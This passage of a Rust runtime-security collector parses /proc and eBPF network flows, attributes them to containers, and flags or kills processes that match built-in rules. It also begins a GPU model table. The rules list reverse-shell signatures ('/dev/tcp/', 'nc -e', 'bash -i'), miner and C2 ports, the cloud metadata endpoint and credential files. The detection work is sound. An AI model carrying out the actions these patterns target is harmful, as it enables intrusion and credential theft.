//! Kiri Observe & Runtime Security collector inside `kiri-initd`.
//!
//! Combines three zero-sidecar Linux telemetry and defense layers:
//! - Zero-instrumentation L4 network flow mapping via `cgroup_skb` eBPF maps merged with
//!   `/proc/net/tcp`, `/proc/net/udp`, and `/proc/<pid>` socket-inode + cgroup attribution.
//! - Runtime syscall and process anomaly detection + active enforcement (`audit` / `enforce`)
//!   covering built-in security rules (`KIRI-SEC-001`..`KIRI-SEC-007`) and declarative user rules.
//! - Direct PCIe / sysfs / hwmon / DRM hardware GPU telemetry with optional `nvidia-smi` enrichment.
#![cfg_attr(not(target_os = "linux"), allow(dead_code))]

use crate::ebpf::{CgroupFlowCollector, FLOW_DIR_INGRESS, FlowKey, FlowValue};
use kiri_node_config::{ObserveConfig, RuntimeSecurityConfig, RuntimeSecurityMode, SyscallRuleConfig};
use kiri_node_proto::NodeStatus;
use kiri_node_proto::observe::{
    AlertSeverity, FlowDirection, FlowVerdict, GpuTelemetrySample, HostMetricSample, NetworkFlow,
    ObserveSnapshot, RuntimeSecurityAlert, SecurityAction,
};
use std::collections::{HashMap, HashSet};
use std::fs;
use std::net::Ipv4Addr;
use std::path::Path;
use std::time::{SystemTime, UNIX_EPOCH};

const MAX_FLOWS_PER_SNAPSHOT: usize = 256;
const CAP_SYS_PTRACE_BIT: u64 = 1u64 << 19;
const CAP_SYS_ADMIN_BIT: u64 = 1u64 << 21;

const INTERACTIVE_SHELLS: &[&str] = &["sh", "bash", "ash", "dash", "zsh"];
const MODULE_TOOLS: &[&str] = &["insmod", "modprobe", "rmmod"];
const SUSPICIOUS_PORTS: &[u16] = &[3333, 4444, 14444, 31337];
const CLOUD_METADATA_IP: &str = "169.254.169.254";

fn now_epoch_secs() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0)
}

// ---------------------------------------------------------------------------------------------
// /proc/net and cgroup pure parsers
// ---------------------------------------------------------------------------------------------

/// One parsed row from `/proc/net/tcp` or `/proc/net/udp`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ProcNetEntry {
    pub local_ip: Ipv4Addr,
    pub local_port: u16,
    pub remote_ip: Ipv4Addr,
    pub remote_port: u16,
    pub state: u8,
    pub inode: u64,
    pub proto: &'static str,
}

fn parse_proc_net_addr(token: &str) -> Option<(Ipv4Addr, u16)> {
    let (ip_hex, port_hex) = token.split_once(':')?;
    if ip_hex.len() != 8 || port_hex.len() != 4 {
        return None;
    }
    let ip_raw = u32::from_str_radix(ip_hex, 16).ok()?;
    let port = u16::from_str_radix(port_hex, 16).ok()?;
    // Linux /proc/net/{tcp,udp} formats the 32-bit IPv4 address in host byte order (little-endian
    // on x86_64 and aarch64), so `to_le_bytes()` yields the network octets `[a, b, c, d]`.
    Some((Ipv4Addr::from(ip_raw.to_le_bytes()), port))
}

/// Parses Linux `/proc/net/tcp` or `/proc/net/udp` table contents into structured socket entries.
pub fn parse_proc_net_table(raw: &str, proto: &'static str) -> Vec<ProcNetEntry> {
    let mut entries = Vec::new();
    for line in raw.lines().skip(1) {
        let cols: Vec<&str> = line.split_whitespace().collect();
        if cols.len() < 10 {
            continue;
        }
        let Some((local_ip, local_port)) = parse_proc_net_addr(cols[1]) else {
            continue;
        };
        let Some((remote_ip, remote_port)) = parse_proc_net_addr(cols[2]) else {
            continue;
        };
        let Ok(state) = u8::from_str_radix(cols[3], 16) else {
            continue;
        };
        let Ok(inode) = cols[9].parse::<u64>() else {
            continue;
        };
        entries.push(ProcNetEntry {
            local_ip,
            local_port,
            remote_ip,
            remote_port,
            state,
            inode,
            proto,
        });
    }
    entries
}

fn is_hex_id(s: &str) -> bool {
    (12..=64).contains(&s.len()) && s.bytes().all(|b| b.is_ascii_hexdigit())
}

fn format_container_id(raw: &str) -> Option<String> {
    let trimmed = raw.trim().trim_end_matches(".scope");
    if trimmed.is_empty() {
        return None;
    }
    if trimmed.len() >= 32 && trimmed.bytes().all(|b| b.is_ascii_hexdigit()) {
        Some(trimmed[..12].to_string())
    } else {
        Some(trimmed.to_string())
    }
}

/// Extracts a container identifier from `/proc/<pid>/cgroup` contents, or `None` for host processes.
///
/// Recognizes Kiri native cgroups (`/kiri/<name>`, `/kiri-cri/<id>`), containerd/CRI scopes
/// (`cri-containerd-<id>.scope`), Docker (`/docker/<id>`, `docker-<id>.scope`), Podman
/// (`libpod-<id>.scope`), and Kubernetes pod leaf cgroups (`/kubepods.../<64-hex>`).
pub fn extract_container_id_from_cgroup(cgroup_text: &str) -> Option<String> {
    for line in cgroup_text.lines() {
        let mut parts = line.splitn(3, ':');
        let _hier = parts.next()?;
        let _ctrls = parts.next()?;
        let path = parts.next()?.trim();
        if path.is_empty() || path == "/" {
            continue;
        }

        let segments: Vec<&str> = path.split('/').filter(|s| !s.is_empty()).collect();
        for (idx, seg) in segments.iter().enumerate() {
            // Scoped runtimes: cri-containerd-<id>.scope, docker-<id>.scope, libpod-<id>.scope, kiri-<id>.scope.
            for prefix in ["cri-containerd-", "docker-", "libpod-", "kiri-cri-", "kiri-"] {
                if let Some(rest) = seg.strip_prefix(prefix)
                    && let Some(id) = format_container_id(rest)
                {
                    return Some(id);
                }
            }

            // Hierarchical runtimes: /kiri/<name>, /kiri/containers/<name>, /kiri-cri/<id>,
            // /docker/<id>, /containerd/<id>.
            if matches!(*seg, "kiri" | "kiri-cri" | "docker" | "containerd")
                && let Some(next) = segments.get(idx + 1)
            {
                if *next == "containers" {
                    if let Some(name) = segments.get(idx + 2)
                        && let Some(id) = format_container_id(name)
                    {
                        return Some(id);
                    }
                } else if let Some(id) = format_container_id(next) {
                    return Some(id);
                }
            }
        }

        // Kubernetes kubepods hierarchy where the leaf segment is a bare container hex ID.
        if segments.iter().any(|s| s.starts_with("kubepods"))
            && let Some(last) = segments.last()
        {
            let clean = last.trim_end_matches(".scope");
            if is_hex_id(clean) {
                return format_container_id(clean);
            }
        }
    }
    None
}

// ---------------------------------------------------------------------------------------------
// Live /proc process scanning and runtime security evaluation
// ---------------------------------------------------------------------------------------------

/// Process snapshot collected from `/proc/<pid>` (or constructed directly in unit tests).
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct ObservedProcess {
    pub pid: u32,
    pub ppid: u32,
    pub uid: u32,
    pub tracer_pid: u32,
    pub cap_eff: u64,
    pub comm: String,
    pub exe: String,
    pub cmdline: String,
    pub container_id: Option<String>,
    pub open_files: Vec<String>,
    pub socket_inodes: Vec<u64>,
}

#[derive(Debug, Default, Clone, Copy, PartialEq, Eq)]
struct ProcStatusFields {
    ppid: u32,
    uid: u32,
    tracer_pid: u32,
    cap_eff: u64,
}

fn parse_proc_status(raw: &str) -> ProcStatusFields {
    let mut fields = ProcStatusFields::default();
    for line in raw.lines() {
        if let Some(rest) = line.strip_prefix("PPid:") {
            fields.ppid = rest.trim().parse().unwrap_or(0);
        } else if let Some(rest) = line.strip_prefix("Uid:") {
            // Fields: real effective saved fs. Prefer effective UID (column 1), falling back to real (0).
            let mut cols = rest.split_whitespace();
            let real = cols.next().and_then(|v| v.parse::<u32>().ok()).unwrap_or(0);
            let eff = cols.next().and_then(|v| v.parse::<u32>().ok()).unwrap_or(real);
            fields.uid = eff;
        } else if let Some(rest) = line.strip_prefix("TracerPid:") {
            fields.tracer_pid = rest.trim().parse().unwrap_or(0);
        } else if let Some(rest) = line.strip_prefix("CapEff:") {
            fields.cap_eff = u64::from_str_radix(rest.trim(), 16).unwrap_or(0);
        }
    }
    fields
}

#[cfg(target_os = "linux")]
fn scan_proc_processes(proc_root: &Path) -> Vec<ObservedProcess> {
    let Ok(entries) = fs::read_dir(proc_root) else {
        return Vec::new();
    };
    let mut procs = Vec::new();
    for entry in entries.flatten() {
        let name = entry.file_name();
        let Some(name_str) = name.to_str() else {
            continue;
        };
        let Ok(pid) = name_str.parse::<u32>() else {
            continue;
        };
        let dir = entry.path();
        let status_raw = match fs::read_to_string(dir.join("status")) {
            Ok(s) => s,
            Err(_) => continue,
        };
        let status = parse_proc_status(&status_raw);
        let comm = fs::read_to_string(dir.join("comm"))
            .map(|s| s.trim().to_string())
            .unwrap_or_default();
        let exe = fs::read_link(dir.join("exe"))
            .map(|p| p.to_string_lossy().into_owned())
            .unwrap_or_default();
        let cmdline = fs::read(dir.join("cmdline"))
            .map(|bytes| {
                bytes
                    .split(|&b| b == 0)
                    .filter(|seg| !seg.is_empty())
                    .map(|seg| String::from_utf8_lossy(seg).into_owned())
                    .collect::<Vec<_>>()
                    .join(" ")
            })
            .unwrap_or_default();
        let container_id = fs::read_to_string(dir.join("cgroup"))
            .ok()
            .and_then(|raw| extract_container_id_from_cgroup(&raw));

        let mut open_files = Vec::new();
        let mut socket_inodes = Vec::new();
        if let Ok(fd_entries) = fs::read_dir(dir.join("fd")) {
            for fd in fd_entries.flatten() {
                if let Ok(target) = fs::read_link(fd.path()) {
                    let t = target.to_string_lossy();
                    if let Some(rest) = t.strip_prefix("socket:[")
                        && let Some(inode_str) = rest.strip_suffix(']')
                        && let Ok(inode) = inode_str.parse::<u64>()
                    {
                        socket_inodes.push(inode);
                    } else if t.starts_with('/') {
                        open_files.push(t.into_owned());
                    }
                }
            }
        }

        procs.push(ObservedProcess {
            pid,
            ppid: status.ppid,
            uid: status.uid,
            tracer_pid: status.tracer_pid,
            cap_eff: status.cap_eff,
            comm,
            exe,
            cmdline,
            container_id,
            open_files,
            socket_inodes,
        });
    }
    procs
}

#[cfg(not(target_os = "linux"))]
fn scan_proc_processes(_proc_root: &Path) -> Vec<ObservedProcess> {
    Vec::new()
}

/// Attribution summary used to join socket inodes and `/proc/net` rows with eBPF flows.
#[derive(Debug, Clone, PartialEq, Eq)]
struct ProcRef {
    pid: u32,
    comm: String,
    container_id: Option<String>,
}

/// Merges eBPF flow map entries with `/proc/net` tables and process socket-inode attribution.
pub fn merge_ebpf_and_proc_flows(
    ebpf_entries: &[(FlowKey, FlowValue)],
    proc_net_entries: &[ProcNetEntry],
    procs: &[ObservedProcess],
    now: u64,
) -> Vec<NetworkFlow> {
    // Map socket inode -> owning process.
    let mut inode_to_proc: HashMap<u64, ProcRef> = HashMap::new();
    for p in procs {
        for &inode in &p.socket_inodes {
            inode_to_proc.entry(inode).or_insert_with(|| ProcRef {
                pid: p.pid,
                comm: p.comm.clone(),
                container_id: p.container_id.clone(),
            });
        }
    }

    // Build lookup indexes from /proc/net rows to owning process.
    type FiveTuple = (&'static str, Ipv4Addr, u16, Ipv4Addr, u16);
    let mut exact_index: HashMap<FiveTuple, ProcRef> = HashMap::new();
    let mut local_port_index: HashMap<(&'static str, u16), ProcRef> = HashMap::new();
    for entry in proc_net_entries {
        if let Some(pref) = inode_to_proc.get(&entry.inode) {
            exact_index.insert(
                (entry.proto, entry.local_ip, entry.local_port, entry.remote_ip, entry.remote_port),
                pref.clone(),
            );
            local_port_index.entry((entry.proto, entry.local_port)).or_insert_with(|| pref.clone());
        }
    }

    let mut out = Vec::new();
    let mut seen_keys: HashSet<(String, String, u16, String, u16, &'static str)> = HashSet::new();

    // 1. Live eBPF flow counters with process/container attribution.
    for (key, val) in ebpf_entries {
        let src_ip = key.src_ipv4();
        let dst_ip = key.dst_ipv4();
        let src_port = key.src_port_host();
        let dst_port = key.dst_port_host();
        let proto: &'static str = match key.proto {
            6 => "tcp",
            17 => "udp",
            1 => "icmp",
            _ => "other",
        };
        let direction = if key.direction == FLOW_DIR_INGRESS {
            FlowDirection::Ingress
        } else {
            FlowDirection::Egress
        };

        let owner = match direction {
            FlowDirection::Egress => exact_index
                .get(&(proto, src_ip, src_port, dst_ip, dst_port))
                .or_else(|| local_port_index.get(&(proto, src_port))),
            FlowDirection::Ingress => exact_index
                .get(&(proto, dst_ip, dst_port, src_ip, src_port))
                .or_else(|| local_port_index.get(&(proto, dst_port))),
        };

        let src_s = src_ip.to_string();
        let dst_s = dst_ip.to_string();
        seen_keys.insert((proto.to_string(), src_s.clone(), src_port, dst_s.clone(), dst_port, direction.as_str()));

        out.push(NetworkFlow {
            src_ip: src_s,
            src_port,
            dst_ip: dst_s,
            dst_port,
            proto: proto.to_string(),
            direction,
            packets: val.packets,
            bytes: val.bytes,
            dropped_packets: val.dropped,
            pid: owner.map_or(0, |o| o.pid),
            process_name: owner.map(|o| o.comm.clone()).unwrap_or_default(),
            container_id: owner.and_then(|o| o.container_id.clone()),
            verdict: if val.dropped > 0 { FlowVerdict::Drop } else { FlowVerdict::Allow },
            last_seen_epoch_secs: now,
        });
    }

    // 2. Fallback / supplement with connected /proc/net sockets not yet present in eBPF map.
    for entry in proc_net_entries {
        // Skip unconnected listening/unbound entries without a remote peer.
        if entry.remote_port == 0 || entry.remote_ip.is_unspecified() {
            continue;
        }
        // For TCP, keep active states (ESTABLISHED=0x01, SYN_SENT=0x02, SYN_RECV=0x03).
        if entry.proto == "tcp" && !matches!(entry.state, 0x01..=0x03) {
            continue;
        }
        let direction = if entry.local_port < 32768 && entry.remote_port >= 32768 {
            FlowDirection::Ingress
        } else {
            FlowDirection::Egress
        };
        let (src_ip, src_port, dst_ip, dst_port) = match direction {
            FlowDirection::Egress => (entry.local_ip, entry.local_port, entry.remote_ip, entry.remote_port),
            FlowDirection::Ingress => (entry.remote_ip, entry.remote_port, entry.local_ip, entry.local_port),
        };
        let src_s = src_ip.to_string();
        let dst_s = dst_ip.to_string();
        if !seen_keys.insert((entry.proto.to_string(), src_s.clone(), src_port, dst_s.clone(), dst_port, direction.as_str())) {
            continue;
        }
        let owner = inode_to_proc.get(&entry.inode);
        out.push(NetworkFlow {
            src_ip: src_s,
            src_port,
            dst_ip: dst_s,
            dst_port,
            proto: entry.proto.to_string(),
            direction,
            packets: 0,
            bytes: 0,
            dropped_packets: 0,
            pid: owner.map_or(0, |o| o.pid),
            process_name: owner.map(|o| o.comm.clone()).unwrap_or_default(),
            container_id: owner.and_then(|o| o.container_id.clone()),
            verdict: FlowVerdict::Allow,
            last_seen_epoch_secs: now,
        });
    }

    out.sort_by(|a, b| {
        b.bytes
            .cmp(&a.bytes)
            .then_with(|| b.packets.cmp(&a.packets))
            .then_with(|| a.dst_port.cmp(&b.dst_port))
            .then_with(|| a.src_ip.cmp(&b.src_ip))
    });
    out.truncate(MAX_FLOWS_PER_SNAPSHOT);
    out
}

/// Persistent state across runtime security evaluation cycles.
#[derive(Debug, Default)]
pub struct SecurityEvalState {
    pub machine_id: String,
    pub hostname: String,
    pub self_pid: u32,
    pub seen_alerts: HashSet<(String, u32, String)>,
    pub enforced_blocks: u64,
    pub alert_seq: u64,
}

fn exe_basename(exe: &str) -> &str {
    exe.rsplit('/').next().unwrap_or(exe)
}

fn is_allowlisted(cfg: &RuntimeSecurityConfig, comm: &str, exe: &str) -> bool {
    let base = exe_basename(exe);
    cfg.allowlist_comms
        .iter()
        .any(|allowed| allowed == comm || (!base.is_empty() && allowed == base))
}

fn matches_sensitive_path(path: &str) -> bool {
    path == "/etc/shadow"
        || path == "/var/lib/kiri/pki"
        || path.starts_with("/var/lib/kiri/pki/")
        || path == "/proc/kcore"
        || path == "/dev/mem"
}

fn matches_miner_or_revshell(comm: &str, cmdline: &str) -> Option<&'static str> {
    let comm_low = comm.to_ascii_lowercase();
    let cmd_low = cmdline.to_ascii_lowercase();
    if comm_low.contains("xmrig") || cmd_low.contains("xmrig") {
        return Some("xmrig");
    }
    ["/dev/tcp/", "nc -e", "ncat -e", "bash -i"]
        .into_iter()
        .find(|&sig| cmdline.contains(sig))
}

fn should_enforce(cfg: &RuntimeSecurityConfig, severity: AlertSeverity, rule_action: Option<&str>) -> bool {
    if let Some(act) = rule_action {
        let lower = act.trim().to_ascii_lowercase();
        if lower == "alert" {
            return false;
        }
        if lower == "block" {
            return true;
        }
    }
    cfg.mode == RuntimeSecurityMode::Enforce
        && matches!(severity, AlertSeverity::Critical | AlertSeverity::High)
}

#[cfg(target_os = "linux")]
fn sigkill_pid(pid: u32) -> bool {
    if pid <= 1 || pid == std::process::id() {
        return false;
    }
    let Ok(raw_pid) = i32::try_from(pid) else {
        return false;
    };
    const SIGKILL: i32 = 9;
    unsafe extern "C" {
        fn kill(pid: i32, sig: i32) -> i32;
    }
    // SAFETY: `raw_pid` is validated (> 1 and != self), and `SIGKILL` (9) is a valid POSIX signal.
    unsafe { kill(raw_pid, SIGKILL) == 0 }
}

#[cfg(not(target_os = "linux"))]
fn sigkill_pid(_pid: u32) -> bool {
    false
}

struct PendingAlert {
    rule_id: String,
    severity: AlertSeverity,
    syscall: String,
    pid: u32,
    ppid: u32,
    uid: u32,
    comm: String,
    exe: String,
    cmdline: String,
    container_id: Option<String>,
    target_path: Option<String>,
    detail: String,
    rule_action: Option<String>,
}

fn evaluate_custom_rule_on_proc(
    rule: &SyscallRuleConfig,
    proc: &ObservedProcess,
    proc_flows: &[&NetworkFlow],
) -> Option<PendingAlert> {
    if rule.comm_pattern.is_none()
        && rule.cmdline_pattern.is_none()
        && rule.path_prefix.is_none()
        && rule.dst_port.is_none()
    {
        return None;
    }
    if rule.container_only && proc.container_id.is_none() {
        return None;
    }
    if let Some(ref pat) = rule.comm_pattern {
        let base = exe_basename(&proc.exe);
        if !proc.comm.contains(pat.as_str()) && !base.contains(pat.as_str()) {
            return None;
        }
    }
    if let Some(ref pat) = rule.cmdline_pattern
        && !proc.cmdline.contains(pat.as_str())
    {
        return None;
    }
    let mut target_path = None;
    if let Some(ref prefix) = rule.path_prefix {
        let matched = proc.open_files.iter().find(|p| p.starts_with(prefix.as_str()))?;
        target_path = Some(matched.clone());
    }
    if let Some(port) = rule.dst_port {
        let matched_flow = proc_flows.iter().find(|f| f.dst_port == port)?;
        if target_path.is_none() {
            target_path = Some(format!("{}:{}", matched_flow.dst_ip, matched_flow.dst_port));
        }
    }
    let syscall = if rule.path_prefix.is_some() {
        "openat"
    } else if rule.dst_port.is_some() {
        "connect"
    } else {
        "execve"
    };
    let severity = AlertSeverity::parse_str(&rule.severity).unwrap_or(AlertSeverity::High);
    Some(PendingAlert {
        rule_id: rule.id.clone(),
        severity,
        syscall: syscall.to_string(),
        pid: proc.pid,
        ppid: proc.ppid,
        uid: proc.uid,
        comm: proc.comm.clone(),
        exe: proc.exe.clone(),
        cmdline: proc.cmdline.clone(),
        container_id: proc.container_id.clone(),
        target_path,
        detail: rule.description.clone(),
        rule_action: rule.action.clone(),
    })
}

/// Evaluates observed processes and network flows against built-in (`KIRI-SEC-001`..`KIRI-SEC-007`)
/// and custom runtime security rules.
///
/// PID 1 and `state.self_pid` are never matched or terminated. Already-reported `(rule_id, pid, comm)`
/// tuples are deduplicated via `state.seen_alerts`. When enforcement is active, `enforce_kill(pid)`
/// is invoked and successful kills increment `state.enforced_blocks`.
pub fn evaluate_processes<F>(
    cfg: &RuntimeSecurityConfig,
    procs: &[ObservedProcess],
    flows: &[NetworkFlow],
    now: u64,
    state: &mut SecurityEvalState,
    mut enforce_kill: F,
) -> Vec<RuntimeSecurityAlert>
where
    F: FnMut(u32) -> bool,
{
    if !cfg.enabled {
        return Vec::new();
    }

    // Index processes by PID and flows by PID.
    let mut proc_by_pid: HashMap<u32, &ObservedProcess> = HashMap::with_capacity(procs.len());
    let mut flows_by_pid: HashMap<u32, Vec<&NetworkFlow>> = HashMap::new();
    for p in procs {
        proc_by_pid.insert(p.pid, p);
    }
    for f in flows {
        if f.pid > 0 {
            flows_by_pid.entry(f.pid).or_default().push(f);
        }
    }

    let mut pending: Vec<PendingAlert> = Vec::new();

    // Per-process rule checks.
    for proc in procs {
        if proc.pid <= 1 || proc.pid == state.self_pid {
            continue;
        }
        if is_allowlisted(cfg, &proc.comm, &proc.exe) {
            continue;
        }
        let base = exe_basename(&proc.exe);

        if cfg.builtin_rules {
            // KIRI-SEC-001: Interactive shell spawned inside a container cgroup.
            if proc.container_id.is_some()
                && (INTERACTIVE_SHELLS.contains(&proc.comm.as_str()) || INTERACTIVE_SHELLS.contains(&base))
            {
                pending.push(PendingAlert {
                    rule_id: "KIRI-SEC-001".into(),
                    severity: AlertSeverity::Critical,
                    syscall: "execve".into(),
                    pid: proc.pid,
                    ppid: proc.ppid,
                    uid: proc.uid,
                    comm: proc.comm.clone(),
                    exe: proc.exe.clone(),
                    cmdline: proc.cmdline.clone(),
                    container_id: proc.container_id.clone(),
                    target_path: None,
                    detail: format!(
                        "interactive shell '{}' spawned inside container {}",
                        proc.comm,
                        proc.container_id.as_deref().unwrap_or("unknown")
                    ),
                    rule_action: None,
                });
            }

            // KIRI-SEC-002: Sensitive credential or raw kernel memory file opened by non-PID1 process.
            if let Some(sensitive) = proc.open_files.iter().find(|p| matches_sensitive_path(p)) {
                pending.push(PendingAlert {
                    rule_id: "KIRI-SEC-002".into(),
                    severity: AlertSeverity::Critical,
                    syscall: "openat".into(),
                    pid: proc.pid,
                    ppid: proc.ppid,
                    uid: proc.uid,
                    comm: proc.comm.clone(),
                    exe: proc.exe.clone(),
                    cmdline: proc.cmdline.clone(),
                    container_id: proc.container_id.clone(),
                    target_path: Some(sensitive.clone()),
                    detail: format!("sensitive file '{}' opened by process '{}'", sensitive, proc.comm),
                    rule_action: None,
                });
            }

            // KIRI-SEC-003: Kernel module load/unload tool executed by non-PID1 process.
            if MODULE_TOOLS.contains(&proc.comm.as_str()) || MODULE_TOOLS.contains(&base) {
                pending.push(PendingAlert {
                    rule_id: "KIRI-SEC-003".into(),
                    severity: AlertSeverity::Critical,
                    syscall: "finit_module".into(),
                    pid: proc.pid,
                    ppid: proc.ppid,
                    uid: proc.uid,
                    comm: proc.comm.clone(),
                    exe: proc.exe.clone(),
                    cmdline: proc.cmdline.clone(),
                    container_id: proc.container_id.clone(),
                    target_path: None,
                    detail: format!("kernel module utility '{}' executed by non-PID1 process", proc.comm),
                    rule_action: None,
                });
            }

            // KIRI-SEC-004: Active ptrace debugger / memory injection attached to monitored process.
            if proc.tracer_pid != 0 {
                pending.push(PendingAlert {
                    rule_id: "KIRI-SEC-004".into(),
                    severity: AlertSeverity::High,
                    syscall: "ptrace".into(),
                    pid: proc.pid,
                    ppid: proc.ppid,
                    uid: proc.uid,
                    comm: proc.comm.clone(),
                    exe: proc.exe.clone(),
                    cmdline: proc.cmdline.clone(),
                    container_id: proc.container_id.clone(),
                    target_path: None,
                    detail: format!(
                        "process '{}' (pid {}) is being traced by TracerPid {}",
                        proc.comm, proc.pid, proc.tracer_pid
                    ),
                    rule_action: None,
                });
            }

            // KIRI-SEC-005: Cryptominer or reverse-shell signature.
            if let Some(sig) = matches_miner_or_revshell(&proc.comm, &proc.cmdline) {
                pending.push(PendingAlert {
                    rule_id: "KIRI-SEC-005".into(),
                    severity: AlertSeverity::High,
                    syscall: "execve".into(),
                    pid: proc.pid,
                    ppid: proc.ppid,
                    uid: proc.uid,
                    comm: proc.comm.clone(),
                    exe: proc.exe.clone(),
                    cmdline: proc.cmdline.clone(),
                    container_id: proc.container_id.clone(),
                    target_path: None,
                    detail: format!("cryptominer or reverse-shell signature '{}' detected in '{}'", sig, proc.comm),
                    rule_action: None,
                });
            }

            // KIRI-SEC-007: Unexpected CAP_SYS_ADMIN or CAP_SYS_PTRACE inside a container cgroup.
            if proc.container_id.is_some() && (proc.cap_eff & (CAP_SYS_ADMIN_BIT | CAP_SYS_PTRACE_BIT)) != 0 {
                let mut caps = Vec::new();
                if (proc.cap_eff & CAP_SYS_ADMIN_BIT) != 0 {
                    caps.push("CAP_SYS_ADMIN");
                }
                if (proc.cap_eff & CAP_SYS_PTRACE_BIT) != 0 {
                    caps.push("CAP_SYS_PTRACE");
                }
                pending.push(PendingAlert {
                    rule_id: "KIRI-SEC-007".into(),
                    severity: AlertSeverity::High,
                    syscall: "setuid".into(),
                    pid: proc.pid,
                    ppid: proc.ppid,
                    uid: proc.uid,
                    comm: proc.comm.clone(),
                    exe: proc.exe.clone(),
                    cmdline: proc.cmdline.clone(),
                    container_id: proc.container_id.clone(),
                    target_path: None,
                    detail: format!(
                        "container process '{}' holds privileged effective capabilities: {}",
                        proc.comm,
                        caps.join(", ")
                    ),
                    rule_action: None,
                });
            }
        }

        // Custom declarative rules against this process.
        let pflows = flows_by_pid.get(&proc.pid).map(Vec::as_slice).unwrap_or(&[]);
        for rule in &cfg.rules {
            if let Some(alert) = evaluate_custom_rule_on_proc(rule, proc, pflows) {
                pending.push(alert);
            }
        }
    }

    // Flow-based built-in rule (KIRI-SEC-006): suspicious outbound ports or cloud metadata from container.
    if cfg.builtin_rules {
        for flow in flows {
            if flow.direction != FlowDirection::Egress {
                continue;
            }
            if flow.pid == 1 || (flow.pid != 0 && flow.pid == state.self_pid) {
                continue;
            }
            let proc = proc_by_pid.get(&flow.pid).copied();
            let comm = proc.map_or(flow.process_name.as_str(), |p| p.comm.as_str());
            let exe = proc.map_or("", |p| p.exe.as_str());
            if !comm.is_empty() && is_allowlisted(cfg, comm, exe) {
                continue;
            }
            let container_id = flow
                .container_id
                .clone()
                .or_else(|| proc.and_then(|p| p.container_id.clone()));

            let bad_port = SUSPICIOUS_PORTS.contains(&flow.dst_port);
            let metadata_from_container = flow.dst_ip == CLOUD_METADATA_IP && container_id.is_some();
            if bad_port || metadata_from_container {
                let reason = if metadata_from_container {
                    format!(
                        "container {} connected to cloud metadata endpoint {}:{}",
                        container_id.as_deref().unwrap_or("unknown"),
                        flow.dst_ip,
                        flow.dst_port
                    )
                } else {
                    format!(
                        "outbound {} connection to high-risk C2/mining port {}:{}",
                        flow.proto, flow.dst_ip, flow.dst_port
                    )
                };
                pending.push(PendingAlert {
                    rule_id: "KIRI-SEC-006".into(),
                    severity: AlertSeverity::Medium,
                    syscall: "connect".into(),
                    pid: flow.pid,
                    ppid: proc.map_or(0, |p| p.ppid),
                    uid: proc.map_or(0, |p| p.uid),
                    comm: comm.to_string(),
                    exe: exe.to_string(),
                    cmdline: proc.map(|p| p.cmdline.clone()).unwrap_or_default(),
                    container_id,
                    target_path: Some(format!("{}:{}", flow.dst_ip, flow.dst_port)),
                    detail: reason,
                    rule_action: None,
                });
            }
        }
    }

    // Also handle port-only custom rules for flows whose PID wasn't in `procs`.
    for rule in &cfg.rules {
        if rule.comm_pattern.is_none()
            && rule.cmdline_pattern.is_none()
            && rule.path_prefix.is_none()
            && let Some(port) = rule.dst_port
        {
            for flow in flows {
                if flow.dst_port != port {
                    continue;
                }
                if flow.pid > 0 && proc_by_pid.contains_key(&flow.pid) {
                    continue;
                }
                if flow.pid == 1 || (flow.pid != 0 && flow.pid == state.self_pid) {
                    continue;
                }
                if rule.container_only && flow.container_id.is_none() {
                    continue;
                }
                if !flow.process_name.is_empty() && is_allowlisted(cfg, &flow.process_name, "") {
                    continue;
                }
                let severity = AlertSeverity::parse_str(&rule.severity).unwrap_or(AlertSeverity::High);
                pending.push(PendingAlert {
                    rule_id: rule.id.clone(),
                    severity,
                    syscall: "connect".into(),
                    pid: flow.pid,
                    ppid: 0,
                    uid: 0,
                    comm: flow.process_name.clone(),
                    exe: String::new(),
                    cmdline: String::new(),
                    container_id: flow.container_id.clone(),
                    target_path: Some(format!("{}:{}", flow.dst_ip, flow.dst_port)),
                    detail: rule.description.clone(),
                    rule_action: rule.action.clone(),
                });
            }
        }
    }

    // Deduplicate and apply enforcement.
    let mut emitted = Vec::new();
    for item in pending {
        let dedup_key = (item.rule_id.clone(), item.pid, item.comm.clone());
        if !state.seen_alerts.insert(dedup_key) {
            continue;
        }
        let enforce = should_enforce(cfg, item.severity, item.rule_action.as_deref());
        let action = if enforce && item.pid > 1 && item.pid != state.self_pid {
            if enforce_kill(item.pid) {
                state.enforced_blocks += 1;
                SecurityAction::Killed
            } else {
                SecurityAction::Alerted
            }
        } else {
            SecurityAction::Alerted
        };

        state.alert_seq += 1;
        emitted.push(RuntimeSecurityAlert {
            id: format!("sec-{now}-{}", state.alert_seq),
            epoch_secs: now,
            machine_id: state.machine_id.clone(),
            hostname: state.hostname.clone(),
            rule_id: item.rule_id,
            severity: item.severity,
            action,
            syscall: item.syscall,
            pid: item.pid,
            ppid: item.ppid,
            uid: item.uid,
            comm: item.comm,
            exe: item.exe,
            cmdline: item.cmdline,
            container_id: item.container_id,
            target_path: item.target_path,
            detail: item.detail,
            acknowledged: false,
        });
    }

    emitted
}

// ---------------------------------------------------------------------------------------------
// Real Linux Hardware GPU Telemetry (sysfs PCIe + hwmon + DRM + optional nvidia-smi)
// ---------------------------------------------------------------------------------------------

fn parse_hex_u32(raw: &str) -> Option<u32> {
    let s = raw.trim();
    let hex = s.strip_prefix("0x").or_else(|| s.strip_prefix("0X")).unwrap_or(s);
    u32::from_str_radix(hex, 16).ok()
}

fn read_u64_file(path: &Path) -> Option<u64> {
    fs::read_to_string(path).ok()?.trim().parse::<u64>().ok()
}

fn gpu_vendor_name(vendor_id: u32) -> String {
    match vendor_id {
        0x10de => "NVIDIA".to_string(),
        0x1002 => "AMD".to_string(),
        0x8086 => "Intel".to_string(),
        other => format!("0x{other:04x}"),
    }
}

fn gpu_model_name(vendor_id: u32, device_id: u32) -> String {
    match (vendor_id, device_id) {
        (0x10de, 0x2330) => "NVIDIA H100 SXM5 80GB".to_string(),
        (0x10de, 0x2331) => "NVIDIA H100 PCIe 80GB".to_string(),
        (0x10de, 0x2335) => "NVIDIA H200 SXM 141GB".to_string(),
        (0x10de, 0x2324) => "NVIDIA H800 PCIe 80GB".to_string(),
        (0x10de, 0x26b5) => "NVIDIA L40".to_string(),
        (0x10de, 0x26b9) => "NVIDIA L40S".to_string(),
        (0x10de, 0x27b8) => "NVIDIA L4".to_string(),
        (0x10de, 0x20b0) => "NVIDIA A100 SXM4 40GB".to_string(),
        (0x10de, 0x20b2) => "NVIDIA A100 SXM4 80GB".to_string(),
